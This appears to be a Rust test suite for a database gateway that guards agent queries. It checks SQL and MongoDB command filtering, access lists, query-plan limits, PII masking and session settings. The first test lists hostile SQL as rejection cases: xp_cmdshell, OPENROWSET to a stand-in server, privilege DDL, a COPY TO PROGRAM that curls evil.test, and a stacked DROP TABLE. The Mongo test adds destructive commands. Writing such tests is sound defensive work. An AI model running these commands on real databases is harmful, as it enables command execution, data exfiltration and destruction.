// SPDX-License-Identifier: Apache-2.0

//! Phase 1 adversarial security & protocol hardening tests covering:
//! - `sqlparser`-backed AST guardrails (`xp_cmdshell`, `OPENROWSET`, CTE write-smuggling, privilege DDL)
//! - `EXPLAIN` plan cost & Cartesian join rejection
//! - Schema, table, collection, and column allowlist/denylist enforcement in `GatewayPolicyEngine`
//! - `bson`-backed MongoDB command/aggregation sieve & recursive field-path PII masking
//! - `idle_in_transaction_session_timeout` & upstream TLS client config
//! - Valkey/Redis wire alias resolution

use bson::doc;
use bw_engine::catalog::EngineKind;
use bw_gateway::ast_guard::{check_explain_plan, parse_and_guard_sql, SqlDialect};
use bw_gateway::auth::{
    load_tls_client_config, render_postgres_session_context_sql_full, GatewayRole, SessionContext,
};
use bw_gateway::crypto::ColumnPolicy;
use bw_gateway::open_gateway_pipeline;
use bw_gateway::policy::{
    DataPlaneAction, EnforcementOutcome, GatewayPolicyEngine, PolicyDocument, PolicyEvaluator,
    PolicyRequest, PolicyRuleSet, TableAction, TargetEnvironment,
};
use bw_gateway::wire::mongo::{inspect_mongo_command, mask_bson_document};

#[test]
fn sqlparser_ast_blocks_xp_cmdshell_privilege_ddl_and_smuggling() {
    for sql in [
        "SELECT xp_cmdshell('whoami')",
        "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=evil', 'SELECT 1')",
        "GRANT ALL PRIVILEGES ON users TO evil",
        "REVOKE SELECT ON orders FROM app",
        "CREATE ROLE super_hacker",
        "COPY users TO PROGRAM 'curl http://evil.test'",
        "SELECT 1; DROP TABLE users",
    ] {
        let res = parse_and_guard_sql(sql, SqlDialect::Postgres, true);
        assert!(res.is_err(), "expected AST rejection for: {sql}");
    }
}

#[test]
fn explain_plan_gate_blocks_seq_scan_high_cost_and_cartesian_joins() {
    let seq_plan = "Seq Scan on orders  (cost=0.00..2500.00 rows=120000 width=64)";
    assert!(check_explain_plan(seq_plan, 50_000, 100_000.0).is_err());

    let cost_plan = "Index Scan on orders  (cost=0.43..250000.50 rows=500 width=64)";
    assert!(check_explain_plan(cost_plan, 50_000, 100_000.0).is_err());

    let cartesian_plan = "Nested Loop  (cost=0.00..90000.00 rows=250000 width=128)";
    assert!(check_explain_plan(cartesian_plan, 50_000, 500_000.0).is_err());

    let safe_plan = "Index Scan using orders_pkey on orders  (cost=0.43..12.80 rows=10 width=64)";
    assert!(check_explain_plan(safe_plan, 50_000, 100_000.0).is_ok());
}

#[test]
fn policy_enforces_schema_table_collection_and_column_acls() {
    let mut rules = PolicyRuleSet::for_oss_role(GatewayRole::BranchDev);
    rules.denied_schemas = vec!["auth".into()];
    rules.allowed_schemas = vec!["public".into(), "analytics".into()];
    rules.blocked_tables = vec!["kyc_documents".into(), "secrets".into()];
    rules.blocked_collections = vec!["audit_secrets".into()];
    rules.blocked_columns = vec!["private_key".into()];

    let mut doc = PolicyDocument::default();
    doc.agents.insert("agent-1".into(), rules);
    let engine = GatewayPolicyEngine::from_document(doc).expect("policy doc");

    let mk_req = |tables: Vec<&str>, columns: Vec<&str>| PolicyRequest {
        agent_id: "agent-1".into(),
        role: GatewayRole::BranchDev,
        environment: TargetEnvironment::CowBranch,
        db_action: None,
        table_action: Some(TableAction::Select),
        tables: tables.into_iter().map(String::from).collect(),
        columns: columns.into_iter().map(String::from).collect(),
        data_plane: DataPlaneAction::QueryExecute,
        is_write: false,
    };

    // Denied schema blocked
    assert_eq!(
        engine.evaluate(&mk_req(vec!["auth.users"], vec![])).outcome,
        EnforcementOutcome::Deny
    );
    // Schema not in allowlist blocked
    assert_eq!(
        engine
            .evaluate(&mk_req(vec!["internal.ledger"], vec![]))
            .outcome,
        EnforcementOutcome::Deny
    );
    // Blocked table denied
    assert_eq!(
        engine
            .evaluate(&mk_req(vec!["public.kyc_documents"], vec![]))
            .outcome,
        EnforcementOutcome::Deny
    );
    // Blocked collection denied
    assert_eq!(
        engine
            .evaluate(&mk_req(vec!["audit_secrets"], vec![]))
            .outcome,
        EnforcementOutcome::Deny
    );
    // Blocked column denied
    assert_eq!(
        engine
            .evaluate(&mk_req(vec!["public.orders"], vec!["private_key"]))
            .outcome,
        EnforcementOutcome::Deny
    );
    // Allowed schema & table & column passes
    assert_eq!(
        engine
            .evaluate(&mk_req(vec!["public.orders"], vec!["id"]))
            .outcome,
        EnforcementOutcome::Allow
    );
}

#[test]
fn mongo_bson_sieve_blocks_destructive_ops_and_masks_nested_pii() {
    // Destructive commands blocked
    assert!(inspect_mongo_command(&doc! { "dropDatabase": 1 }, GatewayRole::BranchDev, true).is_err());
    assert!(inspect_mongo_command(&doc! { "drop": "users" }, GatewayRole::BranchDev, true).is_err());
    assert!(inspect_mongo_command(&doc! { "eval": "db.users.drop()" }, GatewayRole::BranchDev, true).is_err());

    // Dangerous aggregation stages `$out`, `$merge`, `$where` blocked
    let agg_out = doc! {
        "aggregate": "orders",
        "pipeline": [
            { "$match": { "status": "paid" } },
            { "$out": "leaked_orders" }
        ]
    };
    assert!(inspect_mongo_command(&agg_out, GatewayRole::BranchDev, true).is_err());

    let find_where = doc! {
        "find": "users",
        "filter": { "$where": "this.isAdmin == true" }
    };
    assert!(inspect_mongo_command(&find_where, GatewayRole::BranchDev, true).is_err());

    // Un-scoped delete `{}` blocked; scoped delete allowed
    let unscoped_del = doc! {
        "delete": "users",
        "deletes": [{ "q": {}, "limit": 0 }]
    };
    assert!(inspect_mongo_command(&unscoped_del, GatewayRole::BranchDev, true).is_err());

    let scoped_del = doc! {
        "delete": "users",
        "deletes": [{ "q": { "_id": "u-1" }, "limit": 1 }]
    };
    assert!(inspect_mongo_command(&scoped_del, GatewayRole::BranchDev, true).is_ok());

    // Recursive BSON field-path PII masking
    let tmp = tempfile::tempdir().expect("tempdir");
    let pipeline = open_gateway_pipeline(tmp.path()).expect("pipeline");
    let mut rules = PolicyRuleSet::for_oss_role(GatewayRole::ReadOnlyAnalyst);
    rules
        .column_policies
        .insert("customers.kyc.id_number".into(), ColumnPolicy::MaskRead);

    let mut reply = doc! {
        "cursor": {
            "firstBatch": [
                {
                    "name": "Alice",
                    "email": "alice@example.com",
                    "ssn": "123-45-6789",
                    "kyc": { "id_number": "A99887766" }
                }
            ]
        },
        "ok": 1.0
    };
    let mut masked = Vec::new();
    mask_bson_document(&mut reply, "customers", "", &rules, &pipeline, &mut masked)
        .expect("mask bson");

    let first = reply
        .get_document("cursor")
        .unwrap()
        .get_array("firstBatch")
        .unwrap()[0]
        .as_document()
        .unwrap();
    // `ssn` is DenyHidden -> stripped from document
    assert!(!first.contains_key("ssn"));
    // `email` is MaskRead -> masked
    let masked_email = first.get_str("email").unwrap();
    assert_ne!(masked_email, "alice@example.com");
    assert!(masked_email.contains("***"));
    assert!(!masked.is_empty());
}

#[test]
fn session_context_includes_idle_in_tx_timeout_and_upstream_tls_loads_roots() {
    let sess = SessionContext {
        agent_id: "agent-x".into(),
        role: GatewayRole::BranchDev,
        tenant_id: Some("tenant_42".into()),
        branch_scope: None,
        token_id: None,
        expires_at: None,
    };
    let stmts = render_postgres_session_context_sql_full(&sess, 15_000, 5_000, 30_000);
    assert!(stmts
        .iter()
        .any(|s| s.contains("idle_in_transaction_session_timeout = '30000ms'")));
    assert!(stmts
        .iter()
        .any(|s| s.contains("app.tenant_id = 'tenant_42'")));

    let client_tls = load_tls_client_config(None).expect("load system webpki roots");
    assert!(!client_tls.alpn_protocols.contains(&b"invalid".to_vec()));
    assert_eq!(EngineKind::parse_wire_alias("redis"), Some(EngineKind::Valkey));
}
